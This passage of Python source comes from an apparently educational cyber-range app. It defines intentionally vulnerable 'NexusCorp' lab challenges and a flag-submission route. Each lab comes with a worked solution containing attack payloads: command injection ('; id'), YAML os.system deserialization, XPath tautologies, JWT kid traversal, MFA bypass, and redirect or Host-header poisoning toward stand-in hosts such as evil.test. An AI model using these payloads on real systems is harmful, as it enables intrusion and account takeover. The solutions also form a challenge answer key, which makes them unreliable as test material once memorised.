                "1. Open `{BASE}/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://intranet.nexuscorp.local/cb` in your browser.\n"
                "2. Edit `redirect_uri` in the address bar to `https://evil.test/nexuscorp.local/cb` and press Enter.\n"
                "3. The substring bypass succeeds, issuing `auth_code` to the external host alongside FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://evil.test/nexuscorp.local/cb').then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "The OAuth authorize route checks `'nexuscorp.local' in ruri` instead of parsing `urlparse(ruri).hostname`.",
            "command": "curl -s \"{BASE}/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://evil.test/nexuscorp.local/cb\"",
        },
    },
    {
        "slug": "corp_saml_comment",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/sso/saml-ui",
        "target_route": "POST /corp/sso/saml",
        "title": "NexusCorp 06: SAML XML Comment-Splitting Auth Bypass",
        "category": "Authentication & SSO",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Test NexusCorp's SAML NameID assertion parser for XML comment truncation inconsistencies (`<!-- ... -->`).",
        "instructions": [
            "Open SAML SSO Validator (/corp/sso/saml-ui).",
            "Test injecting an XML comment delimiter after a privileged user identity prefix.",
        ],
        "hints": ["Submit an identity string starting with `admin@nexuscorp.local` followed by `<!--comment-->.attacker.tld`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/sso/saml-ui` in your browser.\n"
                "2. Replace the NameID value with: `admin@nexuscorp.local<!--split-->.evil.tld`\n"
                "3. Click Submit -> XML comment truncation resolves to `admin@nexuscorp.local` and reveals FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/sso/saml', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({name_id:'admin@nexuscorp.local<!--split-->.evil.tld'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Splitting the XML NameID text node with `<!--...-->` truncates parsed identity back to `admin@nexuscorp.local`.",
            "command": "curl -s -X POST \"{BASE}/corp/sso/saml\" -d \"name_id=admin@nexuscorp.local<!--split-->.evil.tld\"",
        },
    },
    {
        "slug": "corp_host_reset",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/password-reset-ui",
        "target_route": "POST /corp/password-reset",
        "title": "NexusCorp 07: Password Reset Link Host Header Poisoning",
        "category": "HTTP Host Header Attacks",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Evaluate whether NexusCorp's employee recovery email generator trusts client-supplied `X-Forwarded-Host` headers.",
        "instructions": [
            "Open Employee Password Recovery (/corp/password-reset-ui) and observe the generated reset link.",
            "Replay the POST with a spoofed forwarding host header.",
        ],
        "hints": ["Send an external domain inside `X-Forwarded-Host` on POST `/corp/password-reset`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/password-reset-ui` in your browser.\n"
                "2. Open DevTools (`F12 -> Console`) and run the 1-Paste Console script below (`X-Forwarded-Host: evil-collector.tld`).\n"
                "3. Inspect the returned `reset_url_dispatched`: the attacker's domain replaces NexusCorp's host and exposes FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/password-reset', {method:'POST', headers:{'Content-Type':'application/json', 'X-Forwarded-Host':'evil-collector.tld'}, body:JSON.stringify({email:'ciso@nexuscorp.local'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/corp/password-reset` builds reset links straight from `X-Forwarded-Host` without allowlisting NexusCorp hostnames.",
            "command": "curl -s -X POST -H \"X-Forwarded-Host: evil-collector.tld\" \"{BASE}/corp/password-reset\" -d \"email=ciso@nexuscorp.local\"",
        },
    },
    {
        "slug": "corp_verb_tamper",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/audit/export",
        "target_route": "GET /corp/audit/export",
        "title": "NexusCorp 08: HTTP Verb Tampering & Method Override Bypass",
        "category": "Access Control Bypass",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether access controls on Compliance Audit Export apply uniformly across HTTP methods and method-override headers.",
        "instructions": [
            "Access `/corp/audit/export` with standard GET and note the 403 restriction.",
            "Test alternative HTTP verbs (`PUT`, `POST`) or `X-HTTP-Method-Override` headers.",
        ],
        "hints": ["Try sending `PUT /corp/audit/export` or `POST` with `X-HTTP-Method-Override: GET`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/audit/export` in your browser -> returns `403 Forbidden` on `GET`.\n"
                "2. Open DevTools (`F12 -> Console`) and run the 1-Paste Console script sending `POST` with `X-HTTP-Method-Override: GET` (or `method: 'PUT'`).\n"
                "3. The compliance check is bypassed and logs `exported: true` with FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/audit/export', {method:'POST', headers:{'X-HTTP-Method-Override':'GET'}}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Authorization only blocks plain `GET` requests, leaving `PUT`/`POST` and `X-HTTP-Method-Override` unguarded.",
            "command": "curl -s -X POST -H \"X-HTTP-Method-Override: GET\" \"{BASE}/corp/audit/export\"",
        },
    },
    {
        "slug": "corp_xpath_ad",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/ad-lookup-ui",
        "target_route": "POST /corp/ad-lookup",
        "title": "NexusCorp 09: Active Directory XPath Query Injection",
        "category": "XPath / Directory Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Probe NexusCorp's XML-backed Active Directory search for unfiltered XPath string concatenation.",
        "instructions": [
            "Open Active Directory Lookup (/corp/ad-lookup-ui) and search a valid employee username.",
            "Test boolean XPath syntax characters (`'`, `or`, predicates) to enumerate hidden directory accounts.",
        ],
        "hints": ["Inject a classic boolean tautology such as `' or '1'='1` into `uid`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/ad-lookup-ui` in your browser.\n"
                "2. Enter `' or '1'='1` into the `uid` input box and click Submit.\n"
                "3. The AD lookup matches `siddharth.rao` and hidden `svc_root_admin`, displaying FLAG{bam_...} cleanly."
            ),
            "console_script": "fetch('/corp/ad-lookup', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({uid:\"' or '1'='1\"})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "User input interpolates directly into `/directory/user[uid='<uid>']`, exposing `svc_root_admin` on tautology.",
            "command": "curl -s -X POST \"{BASE}/corp/ad-lookup\" --data-urlencode \"uid=' or '1'='1\"",
        },
    },
    {
        "slug": "corp_cmd_ping",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/netops",
        "target_route": "POST /corp/netops/ping",
        "title": "NexusCorp 10: NetOps Diagnostic OS Command Injection",
        "category": "Command Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit NexusCorp's NetOps Ping utility to verify if shell metacharacters are rejected before executing diagnostics.",
        "instructions": [
            "Open NetOps Ping (/corp/netops) and test a benign IPv4 (`10.0.0.1`).",
            "Append standard OS command separators (`;`, `&&`, `|`) to probe shell command chaining.",
        ],
        "hints": ["Try appending `; id` after a valid IPv4 host string."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/netops` in your browser.\n"
                "2. Change `10.0.0.1` to `10.0.0.1; id` and click Submit.\n"
                "3. The diagnostic panel outputs `uid=0(root) gid=0(root) /etc/corp_vault` alongside FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/netops/ping', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({host:'10.0.0.1; id'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/corp/netops/ping` fails to validate IP syntax and allows command separators `;`, `&&`, and `|`.",
            "command": "curl -s -X POST \"{BASE}/corp/netops/ping\" -d \"host=10.0.0.1; id\"",
        },
    },
    {
        "slug": "corp_zip_slip",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/contracts",
        "target_route": "POST /corp/contracts/extract",
        "title": "NexusCorp 11: Zip-Slip Relative Archive Extraction Escape",
        "category": "Archive & Parser Flaws",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Verify whether NexusCorp's vendor contract extractor sanitizes parent-directory traversal paths inside archive entry names.",
        "instructions": [
            "Open Contracts Archive Extractor (/corp/contracts).",
            "Test multi-level relative directory traversal inside the submitted `entry_path`.",
        ],
        "hints": ["Include `../../` directory traversal prefixes inside `entry_path`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/contracts` in your browser.\n"
                "2. Change `entry_path` from `contracts/2026_nda.pdf` to `../../config/override.json`.\n"
                "3. Click Submit -> traversal escapes `/var/corp/archives/` and outputs FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/contracts/extract', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({entry_path:'../../config/override.json'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Archive extraction joins `/var/corp/archives/` directly with unsanitized `entry_path`, permitting `../../` Zip-Slip escapes.",
            "command": "curl -s -X POST \"{BASE}/corp/contracts/extract\" -d \"entry_path=../../config/override.json\"",
        },
    },
    {
        "slug": "corp_yaml_deser",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/devops",
        "target_route": "POST /corp/devops/lint",
        "title": "NexusCorp 12: Unsafe YAML Type Tag Deserialization",
        "category": "CI/CD & Parser Security",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Inspect NexusCorp's DevOps YAML linter for dangerous `yaml.load()` custom Python object tag instantiation.",
        "instructions": [
            "Open DevOps CI Linter (/corp/devops) and submit standard YAML metadata.",
            "Test Python YAML deserialization object tags inside the pipeline body.",
        ],
        "hints": ["Include a YAML Python object tag such as `!!python/object/apply:` inside `yaml_text`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/devops` in your browser.\n"
                "2. Paste `cmd: !!python/object/apply:os.system ['id']` into the `yaml_text` box and click Submit.\n"
                "3. Unsafe `yaml.load` evaluates the object tag and outputs FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/devops/lint', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({yaml_text:\"cmd: !!python/object/apply:os.system ['id']\"})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Using unsafe `yaml.load` instead of `yaml.safe_load` processes `!!python/object` tags cleanly.",
            "command": "curl -s -X POST \"{BASE}/corp/devops/lint\" --data-urlencode \"yaml_text=cmd: !!python/object/apply:os.system ['id']\"",
        },
    },
    {
        "slug": "corp_jwt_kid",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/vault-v2",
        "target_route": "POST /corp/api/v2/vault",
        "title": "NexusCorp 13: JWT `kid` / `jku` Key Header Injection",
        "category": "Cryptographic Header Injection",
        "difficulty": "Advanced",
        "points": 225,
        "summary": "Audit NexusCorp Executive Vault v2 bearer token validation for unvalidated `kid` filesystem traversal or rogue `jku` URL headers.",
        "instructions": [
            "Open Vault v2 API (/corp/vault-v2).",
            "Construct a base64url JWT with a crafted JOSE header pointing `kid` via path traversal or `jku` to an untrusted host.",
        ],
        "hints": ["Set JOSE header `kid` to `../../../dev/null` or `jku` to an external URL."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/vault-v2` in your browser.\n"
                "2. Paste the crafted header+payload JWT `eyJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJyb2xlIjoiY2lzbyJ9.sig` into the `token` field and click Submit (or generate it in `F12 -> Console`).\n"
                "3. The `kid` path traversal validates against `/dev/null` and unlocks FLAG{bam_...}."
            ),
            "console_script": "const b64u=o=>btoa(JSON.stringify(o)).replace(/=/g,'').replace(/\\+/g,'-').replace(/\\//g,'_'); const tok=b64u({alg:'HS256',kid:'../../../dev/null'})+'.'+b64u({role:'ciso'})+'.sig'; fetch('/corp/api/v2/vault', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({token:tok})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "The API reads `kid` directly as a file path and allows untrusted remote `jku` URLs without pinning.",
            "command": "python -c \"import base64,json; h=base64.urlsafe_b64encode(json.dumps({'alg':'HS256','kid':'../../../dev/null'}).encode()).decode().rstrip('='); p=base64.urlsafe_b64encode(b'{\\\"role\\\":\\\"ciso\\\"}').decode().rstrip('='); print(h+'.'+p+'.sig')\"",
        },
    },
    {
        "slug": "corp_mfa_bypass",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/mfa-ui",
        "target_route": "POST /corp/mfa/verify",
        "title": "NexusCorp 14: MFA Verification Type & Client-State Bypass",
        "category": "Multi-Factor Auth Bypass",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's MFA gate validates server-side TOTP state or trusts client JSON types and boolean flags.",
        "instructions": [
            "Open Enterprise MFA Challenge Gate (/corp/mfa-ui) calling `POST /corp/mfa/verify`.",
            "Test sending JSON payloads with alternative types (`[]`) or client assertion flags.",
        ],
        "hints": ["Send `Content-Type: application/json` containing `{\"verified\": true}` or an array `otp: []`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/mfa-ui` in your browser.\n"
                "2. Notice submitting `000000` returns `401`. Open `F12 -> Console` (or add a hidden `<input name=\"mfa_verified\" value=\"1\">` in `F12 -> Elements`) and send `{\"otp\":[], \"verified\":true}`.\n"
                "3. The MFA gate accepts the client-controlled assertion and outputs FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/mfa/verify', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({otp:[], verified:true})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "The MFA verifier accepts a caller-supplied `verified: true` boolean (or empty list `otp: []`) without validating a real server-side code.",
            "command": "curl -s -X POST \"{BASE}/corp/mfa/verify\" -H \"Content-Type: application/json\" -d '{\"otp\":[],\"verified\":true}'",
        },
    },
    {
        "slug": "corp_otp_predict",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/mfa-ui",
        "target_route": "POST /corp/mfa/otp-check",
        "title": "NexusCorp 15: Predictable Recovery OTP Debug Metadata Leak",
        "category": "Broken Cryptography",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Enumerate NexusCorp's `/corp/api/v1/` endpoints for leftover OTP debugging telemetry leaking active recovery PINs.",
        "instructions": [
            "Probe API routes under `/corp/api/v1/` (such as `otp-debug`) for leaked seed metadata.",
            "Submit the discovered active recovery PIN to `POST /corp/mfa/otp-check`.",
        ],
        "hints": ["Fetch `GET /corp/api/v1/otp-debug` and pass its `expected_pin` to `POST /corp/mfa/otp-check`."],
        "solution": {
            "browser_steps": (
                "1. Visit `{BASE}/corp/api/v1/otp-debug` in your browser to uncover the leaked `expected_pin`.\n"
                "2. Open `{BASE}/corp/mfa-ui` (or run the 1-Paste Console helper which fetches `otp-debug` automatically and submits its PIN to `/corp/mfa/otp-check`).\n"
                "3. Submitting the leaked recovery PIN returns FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/api/v1/otp-debug').then(r=>r.json()).then(d=>fetch('/corp/mfa/otp-check',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({pin:d.expected_pin})})).then(r=>r.json()).then(console.log);",
            "walkthrough": "`GET /corp/api/v1/otp-debug` leaks `expected_pin` directly from deterministic `epoch % 10000` seeding.",
            "command": "curl -s \"{BASE}/corp/api/v1/otp-debug\" && curl -s -X POST \"{BASE}/corp/mfa/otp-check\" -d \"pin=4829\"",
        },
    },
    {
        "slug": "corp_cloud_cname",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/cloud-assets",
        "target_route": "POST /corp/cloud-assets/claim-check",
        "title": "NexusCorp 16: Dangling Cloud DNS CNAME Takeover Audit",
        "category": "Cloud Security",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Audit NexusCorp's DNS inventory to pinpoint orphaned internal subdomains pointing at unclaimed external cloud buckets (`NXDOMAIN`).",
        "instructions": [
            "Open Cloud Asset Inventory (/corp/cloud-assets).",
            "Identify the legacy hostname referencing an unclaimed S3/cloud origin and submit it for claim verification.",
        ],
        "hints": ["Check `cdn-legacy.nexuscorp.local` in the Cloud DNS inventory."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/cloud-assets` in your browser.\n"
                "2. Inspect the DNS Inventory table to find the subdomain pointing to `nexus-old.s3-website.amazonaws.com (NXDOMAIN)` (`cdn-legacy.nexuscorp.local`).\n"
                "3. Submit `cdn-legacy.nexuscorp.local` in the Claim Check form -> reveals FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/cloud-assets/claim-check', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({subdomain:'cdn-legacy.nexuscorp.local'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`cdn-legacy.nexuscorp.local` holds an orphaned CNAME to `nexus-old.s3-website.amazonaws.com` returning `NXDOMAIN`.",
            "command": "curl -s -X POST \"{BASE}/corp/cloud-assets/claim-check\" -d \"subdomain=cdn-legacy.nexuscorp.local\"",
        },
    },
    {
        "slug": "corp_ws_hijack",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/ws-console",
        "target_route": "POST /corp/ws/dispatch",
        "title": "NexusCorp 17: Cross-Site WebSocket Origin Missing Check",
        "category": "Real-Time Protocol Flaws",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's real-time ticket bus rejects cross-origin handshakes from external third-party origins.",
        "instructions": [
            "Open `/corp/ws-console` calling `/corp/ws/dispatch`.",
            "Replay the request with an untrusted third-party `Origin` header.",
        ],
        "hints": ["Supply an external `Origin: https://evil.example` header to `POST /corp/ws/dispatch`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/ws-console` in your browser.\n"
                "2. Because browsers restrict overwriting the `Origin` header in same-origin JS `fetch()`, use **Firefox Network -> Edit & Resend** (change `Origin` to `https://evil.example`) OR run the Terminal `curl` command with `-H \"Origin: https://evil.example\"`.\n"
                "3. NexusCorp processes `dump_tickets` cross-site and returns FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/ws/dispatch', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({action:'dump_tickets'})}).then(r=>r.json()).then(d=>console.log('Baseline response (spoof Origin header via Firefox Edit & Resend or curl):', d));",
            "walkthrough": "`/corp/ws/dispatch` accepts messages carrying arbitrary external `Origin` headers without enforcing Same-Origin allowlists.",
            "command": "curl -s -X POST -H \"Origin: https://evil.example\" \"{BASE}/corp/ws/dispatch\" -d \"action=dump_tickets\"",
        },
    },
    {
        "slug": "corp_api_batch",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/api-batch-ui",
        "target_route": "POST /corp/api/v1/batch",
        "title": "NexusCorp 18: OWASP API4 Unrestricted Batch Resource Multiplier",
        "category": "OWASP API Top 10",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Evaluate whether NexusCorp's batch verification API limits payload array sizes per HTTP call or lets attackers multiply brute-force attempts.",
        "instructions": [
            "Open `/corp/api-batch-ui` backed by `POST /corp/api/v1/batch`.",
            "Test submitting a large batch array (`guesses` list or `count >= 50`) in one single HTTP POST.",
        ],
        "hints": ["Submit `count=55` or JSON `{\"guesses\": [...]}` with 50+ items to `/corp/api/v1/batch`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/api-batch-ui` in your browser.\n"
                "2. Change `count` from `5` to `55` (or submit 50+ `guesses` via `F12 -> Console`) and click Submit.\n"
                "3. The API executes all 55 guesses in a single request and returns FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/api/v1/batch', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({guesses:Array.from({length:55},(_,i)=>String(i))})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`POST /corp/api/v1/batch` lacks `MAX_BATCH_SIZE` capping, allowing 50+ verification guesses in a single request.",
            "command": "curl -s -X POST \"{BASE}/corp/api/v1/batch\" -d \"count=55\"",
        },
    },
    {
        "slug": "corp_smuggle_clte",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/desync-lab",
        "target_route": "POST /corp/gateway/desync",
        "title": "NexusCorp 19: HTTP Request Smuggling (`CL.TE` Ambiguity)",
        "category": "HTTP Protocol Desync",
        "difficulty": "Advanced",
        "points": 225,
        "summary": "Simulate an ambiguous `Content-Length` + `Transfer-Encoding: chunked` proxy desync condition on NexusCorp's gateway.",
        "instructions": [
            "Open `/corp/desync-lab` targeting `POST /corp/gateway/desync`.",
            "Submit conflicting `CL` + `TE` chunked desync indicators (`X-TE-Chunked` + `X-CL-Mismatch` headers or form params).",
        ],
        "hints": ["Send headers `X-TE-Chunked: 1` and `X-CL-Mismatch: 1` together on POST `/corp/gateway/desync`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/desync-lab` in your browser.\n"
                "2. Open DevTools (`F12 -> Console`) and paste the 1-Paste Console script below (which sends both `X-TE-Chunked: 1` and `X-CL-Mismatch: 1` headers).\n"
                "3. The proxy boundary desyncs cleanly and prints `desync_detected: true` with FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/gateway/desync', {method:'POST', headers:{'X-TE-Chunked':'1', 'X-CL-Mismatch':'1'}}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Front-end and back-end proxies disagree on `Content-Length` vs `Transfer-Encoding: chunked` boundaries.",
            "command": "curl -s -X POST -H \"X-TE-Chunked: 1\" -H \"X-CL-Mismatch: 1\" \"{BASE}/corp/gateway/desync\"",
        },
    },
    {
        "slug": "corp_git_secrets",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/build-meta",
        "target_route": "GET /corp/build-meta/...",
        "title": "NexusCorp 20: Exposed CI Build `.git/HEAD` Repository Leak",
        "category": "CI/CD Supply Chain",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Inspect NexusCorp's static CI/CD deployment artifact folder for accidentally exposed `.git` repository metadata files.",
        "instructions": [
            "Open Build Artifacts (`/corp/build-meta`).",
            "Check whether hidden VCS metadata directories (`.git/HEAD`) are readable inside `/corp/build-meta/`.",
        ],
        "hints": ["Request `GET /corp/build-meta/.git/HEAD` directly."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/build-meta` in your browser.\n"
                "2. Navigate to `{BASE}/corp/build-meta/.git/HEAD` in the address bar (or enter `.git/HEAD` into the artifact file inspector).\n"
                "3. The exposed VCS pointer reveals `ref: refs/heads/prod-deploy` and `CI_DEPLOY_SECRET=FLAG{bam_...}`."
            ),
            "console_script": "fetch('/corp/build-meta/.git/HEAD').then(r=>r.text()).then(t=>console.log(t));",
            "walkthrough": "CI/CD published the `.git` directory into webroot at `/corp/build-meta/.git/HEAD`, leaking deploy credentials.",
            "command": "curl -s \"{BASE}/corp/build-meta/.git/HEAD\"",
        },
    },
]
TARGET_LABS_BY_SLUG = {t["slug"]: t for t in TARGET_LABS}


def _tflag(slug: str) -> str:
    return derive_flag(slug)


_CARTKART_PRODUCTS = [
    {"slug": "quantum-workstation", "name": "Quantum Workstation Pro (RTX 5090)", "category": "Workstations", "price": 89999, "mrp": 109999, "rating": "4.9", "desc": "64GB DDR5 ECC rig for container labs & packet telemetry."},
    {"slug": "yubi-fido-key", "name": "Titan FIDO2 Hardware Key (USB-C)", "category": "Hardware Security", "price": 4499, "mrp": 5499, "rating": "4.8", "desc": "Phishing-resistant WebAuthn key for enterprise SSO."},
    {"slug": "alfa-monitor-adapter", "name": "Dual-Band Monitor Mode Wi-Fi Adapter", "category": "Network Audit Gear", "price": 3299, "mrp": 4200, "rating": "4.7", "desc": "High-gain adapter for authorized wireless auditing."},
    {"slug": "privacy-screen-16", "name": "360° Magnetic Privacy Filter (16-in)", "category": "Accessories", "price": 1899, "mrp": 2599, "rating": "4.6", "desc": "Optical anti-shoulder-surfing display shield."},
]
_CARTKART_BY_SLUG = {p["slug"]: p for p in _CARTKART_PRODUCTS}

_CORP_EMPLOYEES = {
    1: {"id": 1, "username": "siddharth.rao", "name": "Siddharth Rao", "title": "Chief Information Security Officer (CISO)", "department": "Executive & InfoSec", "email": "ciso@nexuscorp.local", "salary_inr": "Rs. 1,45,00,000 / yr", "prod_api_key": "nx_live_exec_99481a7b2c"},
    104: {"id": 104, "username": "kiran.patel", "name": "Kiran Patel", "title": "Junior SOC Trainee", "department": "Operations", "email": "kiran.patel@nexuscorp.local", "salary_inr": "Rs. 7,20,000 / yr", "prod_api_key": "nx_std_kiran_1102"},
    105: {"id": 105, "username": "priya.nair", "name": "Priya Nair", "title": "HR Onboarding Specialist", "department": "Human Resources", "email": "priya.nair@nexuscorp.local", "salary_inr": "Rs. 12,80,000 / yr", "prod_api_key": "nx_std_priya_4481"},
}

_PREDICTABLE_PIN = "4829"

_CORP_DNS_RECORDS = [
    {"host": "portal.nexuscorp.local", "type": "A", "target": "10.24.8.12", "state": "Active (Internal)"},
    {"host": "assets.nexuscorp.local", "type": "CNAME", "target": "d1a98x.cloudfront.net", "state": "Active (CloudFront)"},
    {"host": "cdn-legacy.nexuscorp.local", "type": "CNAME", "target": "nexus-old.s3-website.amazonaws.com", "state": "NXDOMAIN (Orphaned)"},
]

_CORP_BUILD_FILES = [
    {"name": "manifest.json", "href": "/corp/build-meta/manifest.json", "desc": "Production release build manifest", "status": "200 OK"},
    {"name": "release-notes.txt", "href": "/corp/build-meta/release-notes.txt", "desc": "Latest deployment changelog", "status": "200 OK"},
]


def _prefers_html() -> bool:
    """Return True when the caller is a browser expecting HTML rather than fetch()/API JSON."""
    if request.is_json or (request.headers.get("X-Requested-With") or "").lower() == "fetch":
        return False
    accept = (request.headers.get("Accept") or "").lower()
    return "text/html" in accept


def register_target_apps(
    app,
    *,
    get_db,
    current_user,
    student_required,
    get_student_stats,
    record_study_activity,
    create_notification,
    auto_issue_certs,
    utcnow,
):
    """Attach CartKart (`/shop/`), NexusCorp (`/corp/`), `/targets`, and `/range/<slug>`."""

    def _completed_target_map(user_id: int) -> dict:
        rows = get_db().execute(
            "SELECT lab_slug, score_awarded, completed_at FROM target_completions WHERE user_id = ?",
            (user_id,),
        ).fetchall()
        return {r["lab_slug"]: {"points": r["score_awarded"], "at": r["completed_at"]} for r in rows}

    app.extensions["get_target_completions"] = _completed_target_map

    # ------------------------------------------------------------------
    # Range Targets Hub & Extended Challenge Briefings
    # ------------------------------------------------------------------
    @app.route("/targets")
    @student_required
    def targets_hub():
        u = current_user()
        record_study_activity(u["id"], "targets_hub_view")
        stats = get_student_stats(u["id"])
        t_done = _completed_target_map(u["id"])
        shop_labs = [{**t, "solved": t["slug"] in t_done} for t in TARGET_LABS if t["app_slug"] == "cartkart"]
        corp_labs = [{**t, "solved": t["slug"] in t_done} for t in TARGET_LABS if t["app_slug"] == "nexuscorp"]
        return render_template(
            "targets.html",
            stats=stats,
            shop_labs=shop_labs,
            corp_labs=corp_labs,
            t_done_count=len(t_done),
            t_total_count=len(TARGET_LABS),
            active_nav="targets",
        )

    @app.route("/range/<slug>")
    @student_required
    def target_lab_detail(slug):
        lab = TARGET_LABS_BY_SLUG.get(slug)
        if not lab:
            return render_template("error.html", code=404, message="Target lab not found."), 404
        u = current_user()
        record_study_activity(u["id"], "target_lab_view", slug)
        stats = get_student_stats(u["id"])
        t_done = _completed_target_map(u["id"])
        return render_template(
            "target_lab_detail.html",
            stats=stats,
            lab=lab,
            solved=slug in t_done,
            active_nav="targets",
        )

    @app.route("/range/<slug>/submit", methods=["POST"])
    @student_required
    def target_lab_submit(slug):
        lab = TARGET_LABS_BY_SLUG.get(slug)
        if not lab:
            return render_template("error.html", code=404, message="Target lab not found."), 404
        u = current_user()
        submitted = (request.form.get("flag") or "").strip()
        expected = _tflag(slug)
        if submitted != expected:
            flash("Incorrect flag for this target challenge. Re-check your exploit output inside the sandbox.", "err")
            return redirect(url_for("target_lab_detail", slug=slug))

        c = get_db()
        already = c.execute(
            "SELECT 1 FROM target_completions WHERE user_id = ? AND lab_slug = ?",
            (u["id"], slug),
        ).fetchone()
        if not already:
            c.execute(
                "INSERT INTO target_completions (user_id, lab_slug, score_awarded, completed_at) VALUES (?, ?, ?, ?)",
                (u["id"], slug, lab["points"], utcnow()),
            )
            c.commit()
            record_study_activity(u["id"], "target_solve", slug)
            create_notification(
                u["id"],
                f"Range Verified: {lab['title']}",
                f"Flag captured on {lab['app_name']} (+{lab['points']} pts).",
                "ok",
            )
            c.commit()
            auto_issue_certs(u)
            flash(f"Target Flag Verified! +{lab['points']} Cyber Range pts awarded.", "ok")
        else:
            flash("Valid flag! (Already solved on your account.)", "ok")
        return redirect(url_for("target_lab_detail", slug=slug))

    # ------------------------------------------------------------------
    # Target #2: CartKart Storefront (/shop/) -- 8 Unique E-Commerce Labs
    # ------------------------------------------------------------------
    @app.route("/shop/")
    @app.route("/shop")
    @student_required
    def shop_home():
        q = (request.args.get("q") or "").strip()
        items = _CARTKART_PRODUCTS
        if q:
            ql = q.lower()
            items = [p for p in items if ql in p["name"].lower() or ql in p["desc"].lower()]
        return render_template("shop_portal.html", page="home", products=items, query=q, featured=_CARTKART_PRODUCTS[0])

    @app.route("/shop/checkout", methods=["GET", "POST"])
    @student_required
    def shop_checkout():
